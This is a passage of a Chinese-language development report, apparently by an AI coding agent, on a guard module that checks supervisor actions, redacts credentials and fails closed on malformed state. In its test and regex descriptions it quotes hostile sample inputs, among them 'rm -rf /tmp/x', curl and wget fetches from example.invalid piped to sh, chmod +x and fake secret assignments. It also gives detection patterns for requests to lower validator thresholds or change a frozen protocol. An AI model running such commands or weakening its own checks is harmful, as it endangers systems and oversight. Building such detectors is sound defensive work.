  见第十三–十五节就地修记录）：
  - `TestValidateAction` 16 项（“自由文本形态 → validate 拒绝”改为
    “valid=True”）：`test_shell_text_in_reason_not_rejected`（L130）、
    `test_patch_text_in_reason_not_rejected`（L136）、
    `test_credential_text_in_reason_not_rejected`（L142）、
    `test_oracle_text_in_reason_not_rejected`（L147）、
    `test_curl_pipe_shell_reason_not_rejected`（L153，第一轮 F2）、
    `test_token_assignment_reason_not_rejected`（L159，第一轮 F2）、
    `test_sk_prefix_key_reason_not_rejected`（L164，第一轮 F2）、
    `test_scope_value_shell_text_not_rejected`（L204，第一轮 F1）、
    `test_scope_value_credential_text_not_rejected`（L211，第一轮 F1）、
    `test_scope_value_oracle_text_not_rejected`（L217，第一轮 F1）、
    `test_curl_url_download_reason_not_rejected`（L235，第二轮 G4）、
    `test_chmod_plus_x_reason_not_rejected`（L241，第二轮 G4）、
    `test_bearer_colon_reason_not_rejected`（L246，第二轮 G4）、
    `test_secret_assignment_reason_not_rejected`（L251，第二轮 G4）、
    `test_expected_output_assignment_reason_not_rejected`（L256，第二轮
    G4）、`test_patch_header_reason_not_rejected`（L261，第二轮 G4）。
  - `TestEvaluateAction` 5 项（“关闭正式通道请求 → deny/escalate_human”
    改为“决策 allow 且 reasons 为空”）：
    `test_formal_admission_request_text_does_not_affect_decision`（L420，
    初版）、`test_training_export_request_text_does_not_affect_decision`
    （L428，初版）、`test_change_frozen_protocol_request_text_not_in_handler`
    （L437，第一轮，另断言 handler 不收 reason + 关闭正式通道标注命中）、
    `test_lower_validator_threshold_request_text_not_in_handler`（L458，第一
    轮，同上）、`test_scope_value_request_text_does_not_affect_decision`
    （L590，第二轮 G4，原断言 scope 值命中 escalate_human）。
  - `TestExecuteAction` 1 项（断言增严、决策不变）：
    `test_recommend_promotion_records_only_no_promote`（L676，初版，本轮增
    断言 handler 收不到 reason）。
  - `TestRound3Regressions` 16 项（H1 10 + H3 6，“拒绝/escalate_human +
    handler 零调用”改为“valid=True / allow + handler 正常调用 + 记录标注”）：
    H1 `test_h1_curl_flag_url_download_not_rejected`（L774）、
    `test_h1_wget_flag_url_download_not_rejected`（L780）、
    `test_h1_secret_colon_assignment_not_rejected`（L786）、
    `test_h1_bearer_equals_assignment_not_rejected`（L791）、
    `test_h1_expected_output_colon_not_rejected`（L796）、
    `test_h1_update_file_patch_header_not_rejected`（L801）、
    `test_h1_curl_multiline_url_not_rejected`（L813）、
    `test_h1_pipe_multi_space_shell_not_rejected`（L819）、
    `test_h1_wget_o_output_flag_url_not_rejected`（L825）、
    `test_h1_api_key_hyphen_assignment_not_rejected`（L831）；
    H3 `test_h3_change_the_frozen_protocol_text_allowed`（L926）、
    `test_h3_lower_the_standard_text_allowed`（L935）、
    `test_h3_relax_the_acceptance_standard_text_allowed`（L944）、
    `test_h3_enable_training_text_allowed_handler_called`（L953，原断言 handler
    零调用，现断言 handler 正常调用 + 标注）、
    `test_h3_update_the_frozen_protocol_text_allowed`（L989）、
    `test_h3_install_the_new_primitive_text_allowed`（L998）。
- 跳过既有测试：0。
- 放宽断言：0——上述 38 项改写全部因用户 2026-12-15 16:13 白名单口径变更
  （自由文本不再是执行拒绝理由）而调整，属口径变更而非放宽：所有结构化
  schema（未知字段/枚举/类型不符 fail-closed）、所有 state 畸形 fail-closed
  deny（预算/接管/scope/digest/升级名单）、deny 时 handler 零调用、`promote`
  spy 零调用、`training_eligible=False` 等断言均原样保留，未放宽、未减弱
  Validator-Oracle 标准。
- 说明：其中 37 项“断言方向由拒绝改为不拒绝”的既有用例，是前三轮为黑名单
  口径新增的“文本形态拒绝”断言（见第十三–十五节）；白名单口径下该类断言
  不再存在，对应文本形态未废弃、降级为记录标注（`_annotate_free_text`），
  形态正则（F2/G4/H1/H3 口径）原样保留。

## 十二、交接验收

- 测试命令（验收窗口）：
  - 常模：`.venv-df/bin/python -m unittest discover -s tests`
  - -O 模：`.venv-df/bin/python -O -m unittest discover -s tests`
  - D1/D2：`.venv-df/bin/python -B -m unittest discover -s d1-d2 -v`
  - 定向（本单范围）：`.venv-df/bin/python -m unittest
    tests.test_supervisor_actions`（第十一轮协调者实测 186 项 OK，`-O` 模同）
- 需人工确认点：
  1. **allowed.txt 更正（旧版报告说法有误）**：`allowed.txt` 位于
     `tmp/data-factory-dev/df-sup-m3-actions/allowed.txt`（本单工单本地
     白名单，列明本单 3 个文件），被 `.gitignore` L5 的 `/tmp/` 规则忽略
     （`git check-ignore` 实测命中 `.gitignore:5:/tmp/`），系工单本地文件、
     非仓库跟踪文件；本单严格按其列明的 3 个文件执行，未动其他任何文件。
     旧版报告“仓库根与上级目录均未找到 allowed.txt”的说法在此更正。
  2. **白名单口径（第四轮，用户 2026-12-15 16:13 决定）**：自由文本
     （`reason`、scope 值内容）不再参与执行决策、不再传 handler（handler 只
     收 `{version, action_kind, evidence_refs}`，scope 键值同样不进 handler，
     第五轮修复）；此前“关闭正式
     通道/改冻结协议/降标准”的 deny + escalate_human 降级为记录标注。本轮
     为按该决定做代码-测试-报告对齐，非擅自放宽；请确认口径即所定。
  3. **记录层脱敏口径**：字段名剥离（`validate_action` 字段扫描与记录层
     共用 `_forbidden_key_label`，`expected` 首分段族为私有 Oracle）与自由
     文本脱敏共用**唯一分段分类器** `_classify_key_segments`（键名先分段：
     `_`/`-`/空格/驼峰边界等价；任一分段 ∈ 凭证词集，或相邻对 ∈
     (api,key)/(access,key)/(private,key)/(secret,key)，或 token/bearer
     处非首分段位或为唯一分段，或 expected 为首分段且后随至少一分段）；
     自由文本按“候选赋值式捕获 + 分类器判定”，命中才整体替换为
     `[REDACTED]`（自首个命中分段起、空格连接不吞键前正常词）；认证方案
     `Authorization:` 按封闭方案词表（Bearer/Basic/Token/ApiKey/Api-Key/
     Api_Key/Digest，大小写不敏感）方案词 + 值整体吃完、先于候选赋值式
     处理；裸 Bearer/Basic 与 `sk-` 密钥材料既有形态保留；既有精确集合
     不放松；原值永不落盘、其余文本保留；`token_budget=`/`secretary=`/
     `token budget`/`validator reject` 等不误伤——实际采用**脱敏**口径
     （非截断、非整段拒绝）；请确认符合“凭证不原文落盘”要求。
  4. 默认接管上限 `DEFAULT_TAKEOVER_LIMIT=1`（config-first，
     `state.takeover_limit` 可覆盖）及其口径（按 state 作用域，通常为每
     batch/task）。
  5. 证据陈旧性口径：`state.current_evidence_digest` 存在时须为合法 64 位
     摘要（畸形 → deny）；`action.evidence_refs` 任一引用与之不符即 deny
     （所有引用必须等于当前摘要）。
  6. 高危 kind 权限标记名：`supervisor_takeover` / `quarantine` /
     `pause_batch`；`RECOMMEND_PROMOTION` / 各 kind 的 handler 由调用方注入
     （确定性工具/既有入口包装），本单未接具体实现；调用方注入的 handler
     若打开正式通道或触发晋升属调用方责任（同 `RECOMMEND_PROMOTION` 边界）。
  7. 全量数字以验收窗口复测为准（本单不跑全量；历史实测记录见第十节）。
- 模拟来源标注：本报告全部执行证据为 mock/simulated（注入 handler、
  `simulated: True` 诊断 fixture），不构成真实生产/真实轨迹。
## 十三、就地修记录（验收 FAIL F1–F4，2026-12-15）

> 验收基线：targets 55 OK；双模全量各 Ran 755 OK skipped=1（609+91+55）；
> D1/D2 6 OK；范围/configs/网络/.env 门禁通过，核心矩阵 40/40。F1–F4 逐条
> 失败，本未提交报告就地更新（非改写已提交历史；本报告此前未提交）。

- **F1 scope 值必须参与禁止内容扫描（阻断）**：原 `validate_action` 只扫字段
  名与 reason，scope 值只查类型/非空，`scope.attempt_id='rm -rf /tmp/x'` 等
  可过校验。修复：scope 全部字符串值与 reason 同一套禁止内容扫描
  （`_annotate_free_text` L918 带 `source` 参数，默认 `reason` 保持原文案），
  problems 指明来源字段（`scope.<key>`）；正常 batch/task/attempt id 不误伤。
  新增 4 项测试（shell/credential/Oracle 各 1 项 + 正常 id 不误伤 1 项）。
- **F2 reason 常见 Shell/密钥写法补全（阻断）**：`_SHELL_TEXT_MARKERS`（L147）
  补管道到 shell 形态 `| sh`/`|sh`/`| bash`/`|bash`（覆盖 curl/wget 管道到
  sh/bash，`run curl http://example.invalid/x | sh` 即被拒）；
  `_CREDENTIAL_TEXT_MARKERS`（L153）补 `token=`/`token:`/`authorization=`/
  `authorization:`；新增 `_FORBIDDEN_TEXT_PATTERNS`（L173）词边界正则
  `\bsk-[a-z0-9]`（裸子串会误伤 `task-1`）。全部短语化，`token
  budget`/`validator reject` 类正常表述不误伤（`test_normal_reason_not_flagged`
  守卫）。新增 4 项测试（curl\|sh、token 赋值、sk- 密钥形态、正常 reason
  不误伤）。
- **改冻结协议/降 Validator 标准必须 deny 并 escalate_human（阻断）**：原报告
  声称 `_FORBIDDEN_REQUEST_PATTERNS` 覆盖协议变更，实际标记集无该项，
  `change frozen protocol wire format` / `lower validator threshold to pass`
  均 allow。修复：`_FORBIDDEN_REQUEST_PATTERNS`（L182）补入改冻结协议/wire
  格式、降 Validator/Oracle 标准/阈值的中英短语（用短语不用裸词
  protocol/validator）；命中与正式准入/训练/导出同级
  （`decision=escalate_human`，reasons 说明）。新增 2 项测试（两条 reason 各
  1 项，execute 路径断言 handler 零调用）；第四节表两行已对齐真实符号/测试。
- **F4 守卫边缘缺口（同轮修）**：
  (a) 陈旧证据：改为“`evidence_refs` 任一引用与当前摘要不符即 deny”（原来只
      要求“包含”当前摘要）；新增测试 [当前, 陈旧] 混合引用被 deny。
  (b) 重复升级：`escalated_attempt_ids` 非空且 kind 为 RETRY/TAKEOVER 时，
      scope 缺 `attempt_id` 即 deny（无法证明不是已升级 attempt）；attempt_id
      存在且不在名单内仍 allow；REPLAN 等非升级类不受此限。新增 2 项测试。
  (c) 畸形安全字段 fail-closed、缺失保持默认：`current_evidence_digest` 存在
      但非 64 位摘要、budget 计数器存在但非 int（如字符串 `'0'`）、
      `escalated_attempt_ids` 存在但非 list/tuple/set 形态 → deny 并说明；
      缺失仍静默走默认（empty state / missing budget 既有用例原样通过）。
      新增 3 项测试。
- **数字对齐**：原报告“492 行”/“预期全量 515”均按修复后实测改正（557 行 /
  771 项）；第二、三、九节行号全部更新为修复后真实行号（行号是路标，符号为准）。
- **测试改动清单（无瞒报）**：新增 16 项；修改既有测试 0；跳过 0；放宽断言 0。

## 十四、就地修记录（验收 FAIL G1–G4，2026-12-15）

> 验收基线：targets 71 OK（常模与 -O）；双模全量各 Ran 771 OK skipped=1
> （700+71）；D1/D2 6 OK；范围/configs/网络门禁通过。G1–G4 全部在原
> task.md 口径内，不改契约；本未提交报告就地更新（非改写已提交历史）。

- **总原则（贯穿 G1–G3，防逐条打地鼠）**：安全相关 state 字段「缺失」才
  走既有默认；「存在但畸形」一律 fail-closed deny 并在 reasons 说明，绝不
  静默重置为默认值或跳过校验。同类字段（预算、计数、上限、batch/task/
  attempt 标识、digest、升级名单）均按此原则自查，不止修验收点名的最小
  复现。
- **G1 预算畸形 fail-open（阻断）**：原 `evaluate_action` 仅在 budget 为
  dict 时校验，`state.budget=None/[]/'0'` 时 RETRY/REPLAN/TAKEOVER 仍
  allow。修复：budget 键存在但非 dict → **对全部 kind 一律 deny**（既
  有用例自查未破，按工单优先一律 deny 并说明）；budget dict 内
  `calls_remaining`/`tokens_remaining` 存在但非 int / 为 bool / 为负 →
  deny（字符串 `'0'` 第一轮已修，本轮补 bool 与负数自查）。新增 5 项回归
  （budget=None、budget=[]、bool 计数、负计数、execute 路径 budget='0'
  断言 deny 且 handler 零调用）。
- **G2 接管上限畸形被重置（阻断）**：原 `takeover_count` 非 int/负数被
  重置为 0、`takeover_limit` 非 int/<1 被重置为默认，`takeover_count='999'`、
  `takeover_limit=0` 的 TAKEOVER 仍 allow。修复：两字段存在但畸形（非
  int、bool、count<0、limit<1）→ deny，不重置；缺失才走默认。新增 4 项
  回归（count='999'、count=-1、limit=0、limit=True）。
- **G3 scope 边界畸形 fail-open（阻断）**：原仅在 state 标识为 str 时才
  比较，`state.batch_id=123`、`scope.batch_id='OTHER'` 仍 allow；且未校验
  `state.attempt_id` 与 `scope.attempt_id` 一致性。修复：state 的
  batch_id/task_id/attempt_id 存在但非非空 str → deny；存在且合法 → scope
  对应字段必须与之相等，缺失与不等均 deny（与第一轮“升级名单非空 + 缺
  attempt_id deny”合并，未回退）；state 未提供某标识 → 维持既有行为。
  新增 5 项回归（batch_id=123、task_id 空白串、attempt_id 不等、state 有
  attempt_id 而 scope 缺、正常相等仍 allow）。
- **G4 禁止文本标记漏检（阻断）**：六条 reason（`run curl
  http://example.invalid/x`、`chmod +x /tmp/x`、`use bearer: abc123`、
  `secret=<redacted>`、`expected_output=42`、`*** Begin Patch`）原
  valid=True 且 allow，现全部拒绝（validate 拒绝，与同类既有处置一致）：
  curl/wget 带 URL 下载形态（补 `curl http://` 等 4 条）、chmod 模式形态
  （词边界正则 `\bchmod\s+(?:[ugoa]+\+x|\+x|\d{3,4})\b`，裸 `chmod` 不
  误伤）、`bearer:` 与 `secret=` 赋值形态、`expected_*` 赋值形态正则
  （`expected_[a-z0-9_]+\s*=`，裸 `expected_results` 标记保留）、补丁头
  形态 `*** Begin Patch`。同一套扫描继续适用于 scope 全部字符串值（F1 未
  回退）；另「关闭正式通道/改冻结协议/降标准」类禁止请求标记现对 scope
  全部字符串值同扫（新增回归断言 scope.task_id='start training' →
  escalate_human）。正常表述不误伤：`token budget`、`validator reject`、
  裸 `curl`、正常 batch/task/attempt id 仍通过（既有守卫 + 新增
  `test_new_markers_do_not_flag_normal_reason`）。
- **RECOMMEND_PROMOTION 责任边界（如实写明）**：本模块不 import
  `primitive_ingest`、从不调用 `promote`——这仅证明**模块自身**不触发
  promote；晋升建议的实际执行路径是调用方注入的 handler（如
  `RECOMMEND_PROMOTION` handler），其是否导致实际晋升/准入属调用方责任，
  不在本模块保证范围。测试的 `promote` spy 零调用断言仅针对模块层面，
  不夸大。
- **报告对齐**：原报告全量数字 755 已过期（55 项基线）；按 700 + 修复后
  targets 93 项改正为 793 项（以验收实测为准，本轮验收实测 71 项时 771 =
  700+71）。第二、三、四、五、九节行号全部更新为修复后真实行号（行号是
  路标，符号为准）；`data_factory/supervisor_actions.py` 行数 557→618、
  测试数 71→93；禁止事项表与校验点逐条核对真实符号。
- **测试改动清单（无瞒报）**：新增 22 项；修改既有测试 0；跳过 0；放宽
  断言 0（既有用例与更严口径无直接冲突，无需改严）。


## 十五、就地修记录（验收 FAIL H1–H3，2026-12-15）

> 验收基线（第三轮实测）：targets 93 OK（常模与 -O 模）；双模全量各 Ran 793
> OK skipped=1（700+93，该 793 以验收实测为准）；D1/D2 6 OK；范围/configs/
> 网络门禁通过。H1–H3 失败全部在原 task.md 口径内，不改契约；失败项均为
> targets 之外的内容验收（验收窗口定向探针），测试层面双模全量此前为绿。
> **本轮两条总原则**（防逐条打地鼠，按原则自查同类，不止修验收点名的最小
> 复现）：
> (a) 安全相关 state 字段**缺失**才走既有默认；**存在但畸形**一律
> fail-closed deny，**与 action kind 无关**（不只在该字段“相关”的 kind 上
> 才校验），绝不静默重置/跳过。
> (b) 禁止文本扫描用**形态/正则**口径而非字面量枚举：命令与目标之间可带
> 旗标/参数、赋值分隔符 `=` 与 `:` 等价、短语中可插入冠词/副词等填充词，
> 都不得绕过；同时不得裸词误伤正常表述（保留既有正常表述断言并按需新增）。

- **H1 禁止文本形态漏检（阻断）**：六条 reason `curl -s
  https://example.invalid/x`、`wget -qO- http://example.invalid/x`、`use
  secret: abc123`、`use bearer=abc123`、`check expected_output: 42`、`***
  Update File: x.py` 原 valid=True 且 allow，现全部拒绝（validate 拒绝，与
  同类既有处置一致）。修复口径（正则形态）：
  - Shell 下载：`\b(?:curl|wget)\b[\s\S]*\bhttps?://` —— curl/wget 后
    （可带任意旗标/参数）出现 http(s) URL；不再只匹配 `curl http://`
    字面量。同类自查：旗标在 URL 前后、多旗标、`-o`/`-O` 输出文件形态、
    命令与 URL 之间隔换行（`.*` 改 `\s\S` 类，跨行不得绕过）均命中。
  - 管道到 shell：`| sh`/`|sh`/`| bash`/`|bash` 4 条字面量保留 + 新增
    `\|\s*(?:bash|sh)\b`（`|` 与 shell 词之间任意空白，`|  sh` 命中；
    `| sum` 类正常词形不误伤）。
  - 密钥赋值：密钥词（api_key/private_key/access_token/refresh_token/
    secret_key/credentials/credential/password/passphrase/secret/token/
    bearer/authorization）后接 `=` 或 `:`（可有空格）再带值——**两种分隔
    符对每个词都覆盖**（原仅部分词有 `=` 或字面形态，`secret:`/
    `bearer=` 漏检即因此）；复合词下划线/连字符/空格拼写等价（`api-key:
    x` 命中）；13 条字面量保留。
  - 私有 Oracle：`expected_[a-z0-9_]+\s*[=:]` —— `=`/`:` **两种分隔符都
    覆盖**（原仅 `=`，`expected_output: 42` 漏检即因此）；裸
    `expected_results` 字面量保留。
  - 补丁头：`\*\*\*\s*(?:begin patch|update file|add file|delete
    file|rename from|rename to|end patch)` —— 覆盖 `*** Begin Patch`/
    `*** Update File: x.py`/`*** Add File:`/`*** Delete File:` 等形态；
    `diff --git`/`--- a/`/`+++ b/` 字面量保留。
  - 同一套扫描继续适用于 scope 全部字符串值（前两轮口径未回退，
    `test_scope_value_forbidden_request_marker_escalates_human` 等原样通过）。
  - 正常表述不误伤：`token budget`、`validator reject`、正常 batch/task/
    attempt id、含 `curl`/`wget`/`secret`/`token` 等词但非命令/非赋值形态
    仍通过（保留既有 `test_normal_reason_not_flagged`、
    `test_new_markers_do_not_flag_normal_reason` 断言；新增
    `test_h1_sensitive_word_non_assignment_normal_allowed`（敏感词但非
    赋值/命令形态）、`test_h1_pipe_word_shape_normal_allowed`（`| sum`
    词形）各 1 例）。
  - 新增回归：12 项（点名六条 reason 各 1 例拒绝 + 同类自查 4 项 + 正常
    表述 2 项）。
- **H2 安全 state 字段 fail-closed 不完整（阻断）**：scope 与 state 均绑定
  batch_id/task_id/attempt_id 时，五例 `escalated_attempt_ids=[123]`+
  RETRY、`['']`+RETRY、`'A-1'`（字符串而非名单）+DEFER、
  `takeover_count='999'`+RETRY、`takeover_limit=0`+RETRY 原 allow，现
  全部 deny 并在 reasons 说明。修复口径（按原则 (a) 全面自查，不止这五
  例）：全部畸形检查先于 kind 相关检查执行、**与 kind 无关**；逐字段口径
  与理由：
  | state 字段 | 缺失（静默走默认） | 存在但畸形（一律 deny，与 kind 无关） | kind 相关部分（既有策略，未动） |
  |---|---|---|---|
  | `batch_id`/`task_id`/`attempt_id` | 该标识不做绑定检查 | 非非空 str → deny | 合法 → scope 必须绑定同值（缺失/不等 deny） |
  | `current_evidence_digest` | 跳过新鲜度检查 | 非 64 位十六进制 str → deny | 合法 → 全部 evidence_refs 必须等于它（不符 = stale deny） |
  | `budget` | 不做预算检查 | 非 dict → deny；计数存在但非 int/为 bool/为负 → deny | 合法计数 <1 仅 deny RETRY/REPLAN/TAKEOVER |
  | `permissions` | 非高危 kind 不受影响 | 非 dict → deny；任一标记非 bool → deny | TAKEOVER/QUARANTINE/PAUSE_BATCH 须本 kind 标记显式 True |
  | `takeover_count`/`takeover_limit` | 默认 0/`DEFAULT_TAKEOVER_LIMIT` | 非 int/bool/count<0/limit<1 → deny，不重置为默认 | count>=limit 上限本身仅对 TAKEOVER 强制 |
  | `escalated_attempt_ids` | 不做防重复升级 | 非 list/tuple/set/frozenset → deny；**任一元素非非空 str → deny**（第三轮补元素级） | 名单非空时守卫仅作用于 RETRY/TAKEOVER |
  - 说明：`escalated_attempt_ids` 沿用既有口径接受 list/tuple/set/
    frozenset（不只 list/set）；元素校验同等严格（必须非空 str），字符串/
    bytes/dict/数值容器一律畸形。
  - 新增回归：8 项（点名五例各 1 项 deny，其中 1 项在 execute 路径断言
    handler 零调用；不相关 kind 自查 2 项：DEFER+digest 畸形、DEFER+
    permissions 非 dict，另 DEFER+`escalated_attempt_ids` 字符串 1 项——
    自查结论：全部安全字段畸形检查均与 kind 无关，不存在“不相关 kind
    跳过校验”的字段）。
- **H3 禁止请求短语过窄（附加风险，本轮一并修）**：`change the frozen
  protocol` 原 allow（只匹配精确短语 `change frozen protocol`）。修复：禁
  止请求短语（改冻结协议/降标准/开正式通道类）按**词序形态**匹配——动词
  与宾语之间允许插入冠词/形容词/副词等填充词；`_FILLER_WORDS` 由 26 词扩
  至 36 词（补 `new`/`old`/`final`/`whole`/`entire`/`base`/`default`/
  `shared`/`public`/`other` 等形容词形态）。自查同类（以现有标记表为准
  逐条泛化，不新造禁止类别）：冻结协议/wire 格式修改的动词集扩展
  `update`/`revert`（`update the frozen protocol` 命中）；降标准/阈值动
  词集扩展 `weaken`；`lower the standard`、`relax the acceptance
  standard`、`enable training`、`enable formal export`、`install the new
  primitive` 均命中。同一套扫描适用于 scope 值（口径未回退）。中文标记保
  持精确字面语义（不引入中文填充词泛化，系前两轮既有口径）。正常表述不
  误伤：`frozen protocol unchanged`、`standard validator check` 仍通过
  （新增断言 2 项）。新增回归：8 项（填充词/动词扩展拒绝 6 项 + 正常表述
  通过 2 项）。
- **报告对齐**：报告数字按 700 + 修复后 targets 121 = 821 改正（第三轮
  验收实测双模全量各 Ran 793 OK skipped=1，793 = 700+93 以验收实测为准，
  此处原样引用；verify.md 里“本批前基线 609”是旧口径，当前仓库基线 700，
  本报告统一按 700 计——此口径差异在此写明，按工单不必等人工确认）。第
  二、三、四、五、九、十、十二节行号、测试数、禁止事项表与校验点逐条核对
  真实符号（行号是路标，符号为准）。H1 报告原称已覆盖“curl/wget 带 URL
  下载形态”（第二轮措辞，实际仅为 4 条零旗标字面量，正是 `curl -s
  https://…` 漏检的原因）改正为真实覆盖面：任意旗标/参数/换行正则 + 零
  旗标字面量。RECOMMEND_PROMOTION 责任边界如实写明：本模块不 import
  `primitive_ingest`、从不调用 `promote`——这仅证明**模块自身**不触发
  promote；晋升建议的实际执行路径是调用方注入的 handler，其是否导致实际
  晋升/准入属调用方责任，不在本模块保证范围；测试的 `promote` spy 零调用
  断言仅针对模块层面，不夸大。
- **测试改动清单（无瞒报）**：新增 28 项（H1 12 + H2 8 + H3 8）；修改既
  有测试 0；跳过 0；放宽断言 0（既有用例与第三轮更严口径无直接冲突，无需
  改严）。

## 十六、就地修记录（第四轮：白名单口径收尾，2026-12-15）

> 口径变更来源：用户 2026-12-15 16:13 决定（守卫形态由黑名单文本扫描改为
> 白名单结构化字段）。第四轮修复的代码与测试在前一轮（2026-12-15 19:15
> 前）已落地：协调者实测定向 140 项常模与 -O 均 OK；前一轮在写报告 patch
> 阶段超时（rc=124）未闭环。本轮只做收尾：自检复测 + 报告逐条对齐；代码
> 经核对与白名单契约一致，未发现需修正的不一致，故本轮未改代码、未改测试
> （未退回黑名单补形态、未新增文本形态扫描作为执行拒绝理由）。

- **代码（前一轮已落地，本轮核对未动）**：
  - `evaluate_action`（L479）决策路径不再读取自由文本内容；原“关闭正式
    通道请求 → deny + escalate_human”分支移除，该形态降级为记录标注（第三
    节第 8 项）。
  - `execute_action`（L683）：handler 只收校验后的结构化子集
    `{version, action_kind, scope, evidence_refs}`（自由文本 `reason` 不传）；
    所有回执（deny/allow/escalate_human/handler 异常）统一经
    `sanitize_record`。
  - 记录层 `sanitize_record`（L862）：顶层字段白名单
    `_RECORD_ALLOWED_FIELDS`（L332）+ 禁止字段名递归剥离（含 `expected_*`
    前缀族，`_forbidden_key_label` L913）+ 自由文本凭证/Oracle 赋值形态脱敏
    （4 条脱敏正则 L401–L423，`[REDACTED]`，原值永不落盘；第十一轮起
    自由文本不落盘、只落摘要，见第二十节）。
  - 记录标注 `_action_record_annotations`（L816）/ `_annotate_free_text`
    （L840）：此前黑名单形态（含 F2/G4/H1/H3 形态正则与 `_FILLER_WORDS` 36
    词填充词口径）原样保留，但命中只追加 `receipt.annotations`、不改决策。
  - fail-closed 各项（state/预算/接管/scope/升级名单畸形、scope 缺绑定或
    不符、陈旧证据、预算/接管/重复升级 deny、handler 缺失 escalate_human、
    deny 零 handler 调用、无隐藏重试、RECOMMEND_PROMOTION 不触发 promote）
    全部保持，见第三节。
- **测试**：改写既有 38 项 + 新增 19 项（逐条见第十一节），定向 140 项常模
  与 -O 模均 OK（本轮复测）。
- **报告对齐**：第一至十二节按当前实现改写（白名单契约、标注降级、记录层
  脱敏口径、140 项实测与 959/1257 行数）；旧全量数字 821 作废删除，全量
  改注“以验收实测为准”（第十节）；旧版“allowed.txt 未找到”的错误说法更正
  （第十二节第 1 点）；行号全部更新为当前真实行号（行号是路标，符号为准）。
- **口径取代说明**：第十三节（F1–F4）、第十四节（G4）、第十五节（H1/H3）
  中“执行层拒绝文本形态”的记载为前三轮当时的历史记录，原样保留不重写；
  其对应文本形态的现行口径为**仅记录标注、不改决策**（第三、3b、四、十二
  节）。两处冲突时以本轮口径为准。
- **测试改动清单（无瞒报）**：本轮新增 19 项、改写既有用例 38 项（口径
  变更，非放宽）、跳过 0、放宽 0。

## 十七、就地修记录（第五轮：ds 验收 4 契约修复，2026-12-15 21:25 FAIL 后）

> 上一轮 fix（2026-12-16 01:40）超时（rc=124）未闭环：ds 验收（2026-12-15
> 21:25 FAIL）4 契约阻断的代码修复与 12 项新增回归已落地，协调者实测定向
> 152 项常模/-O 均 OK，报告头已更新到 152，第十七节未写完。4 契约阻断清
> 单以 tests/test_supervisor_actions.py `TestRound5Regressions` docstring
> （L1259）为准：1) scope values never reach the handler action；
> 2) record-layer credential redaction is complete；3) a non-dict state
> fails closed；4) non-string action/scope keys never raise in
> validate_action。本轮（2026-12-16）只做报告收尾：代码逐项核对与 4 契约
> 事实一致，自检未发现不符，故本轮未改代码、未改测试。

- **契约 (a) scope 自由文本不进 handler**：`execute_action`（L728）分派时
  构造的 `handler_action`（L809）只保留 `{version, action_kind,
  evidence_refs}`；scope 键值与 `reason` 均不传，`state` 为调用方受信状态、
  原样传入（`handler(handler_action, state)`）。回归：
  `TestRound5Regressions.test_scope_values_never_reach_handler_action`
  （L1271）——scope 绑定受信 state 且填入投毒文本（shell 管道、凭证赋值
  形态），决策仍 allow、handler 恰调用 1 次、收到 `handler_action` 键集恰
  为 `{version, action_kind, evidence_refs}`、投毒文本不在其 repr 中、
  `training_eligible=False`。
- **契约 (b) 记录层脱敏补全**：4 条模块级脱敏正则（L401–L423）全部大小写
  不敏感（`re.IGNORECASE`）、值整体吃掉（带引号值 `"…"`/`'…'` 整体吃掉、
  不留半截值）；Bearer 形态（L368，
  `(?:authorization\s*[:=]\s*)?bearer\s+\S+`）同时覆盖 `Authorization:
  Bearer <value>` 与裸 `Bearer <value>`；键名判定 `_forbidden_key_label`
  （L963）归一化后匹配（小写、连字符/空格归一为下划线、赋值形态键取名字
  部分），`_CREDENTIAL_FIELD_KEYS`（L169）第五轮增 `secret_key` /
  `aws_secret_access_key`，`_sanitize_value`（L988）对 handler 返回值
  `result` 内部递归剥离；被剥离的凭证/私有 Oracle 字段标注只带通用类别名、
  不拼原始字段名（`_is_forbidden_key` L1003 /
  `_annotate_stripped_top_field` L951，防凭证赋值形态随标注落盘）；
  `_redact_string`（L1014）命中统一替换 `[REDACTED]`（L353），原值永不
  落盘。回归 8 项（均 `TestRound5Regressions`）：
  `test_redact_password_assignment_case_insensitive`（L1308，
  `Password=hunter222`）、`test_redact_api_key_mixed_case_assignment`
  （L1312，`Api_Key=abc123`）、`test_redact_authorization_bearer_scheme`
  （L1316，`Authorization: Bearer tok-xyz99`）、
  `test_redact_bare_bearer_value`（L1321，裸 `Bearer`）、
  `test_redact_aws_secret_access_key_lowercase`（L1325，小写环境赋值
  `aws_secret_access_key=abcd1234`）、
  `test_redact_quoted_api_key_value_no_half_left`（L1329，带引号值
  `api_key="my secret value 42"` 整体吃掉、无半截残留）、
  `test_strip_nested_credential_key_variants`（L1339，嵌套于 `result` 的
  8 键变体（`secret_key`/`Secret-Key`/`aws_secret_access_key`/`AWS Secret
  Access Key`/`API Key`/`api_key`/`expected_output`/`Expected-Output`）
  递归剥离、值不落盘、标注仅含 credential / oracle 通用类别）、
  `test_strip_keeps_counter_fields`（L1365，正常计数字段
  `calls_remaining`/`tokens_remaining`/`token_count` 精确匹配不误剥、无
  stripped 标注）。
- **契约 (c) 非 dict state fail-closed**：`evaluate_action`（L512）入口
  检查（L555）：state 非 dict（None/list/str/int）→ deny，reasons 说明
  state 畸形且绝不转空 dict（“never coerced to an empty dict”），并附
  “handoff to human recommended”；`execute_action` 在 handler 查找前返回
  deny 回执 → handler 零调用。回归：
  `TestRound5Regressions.test_non_dict_state_fail_closed_evaluate_and_
  execute`（L1379）——None/[]/'state'/7 逐一：evaluate deny（reasons 含
  malformed state）、execute deny、handler 调用数 0、
  `training_eligible=False`。
- **契约 (d) 非字符串键永不抛 TypeError**：`validate_action`（L429）：顶层
  非字符串键（L452）→ problems “action field names must be strings;
  non-string key(s): …”；scope 非字符串键（L486）→ “scope key must be a
  string, got …”；两者均返回 `{valid: False, problems: [...]}` 且不抛异常；
  字段名递归扫描 `_scan_forbidden_fields`（L846）先 `isinstance(key, str)`
  判定再归一化，非字符串键不进入字符串操作路径。回归 2 项：
  `test_validate_non_string_action_key_never_raises`（L1408，
  `action[1]='x'`：validate 返回 dict、valid=False、problems 含 non-string
  key、不抛 TypeError；execute 路径 deny 且 handler 零调用）、
  `test_validate_non_string_scope_key_never_raises`（L1427，scope
  `{'batch_id': 'B1', 2: 'T1'}`：validate 返回 {valid: False, problems
  （含 scope key）}，evaluate deny）。
- **测试改动清单（无瞒报）**：第五轮修复轮新增 12 项（均
  `TestRound5Regressions`，L1258 起；定向 140→152）、改写既有 0、跳过 0、
  放宽 0；全部模拟 handler / 隔离 state，无真实 Store/网络/模型调用。
  2026-12-16 收尾轮改代码 0、改测试 0，仅改本报告。
- **数字对齐**：定向 152；全量预期 852＝700+152（以验收窗口实测为准，本
  单不跑全量）；全报告不出现 609+140 口径。
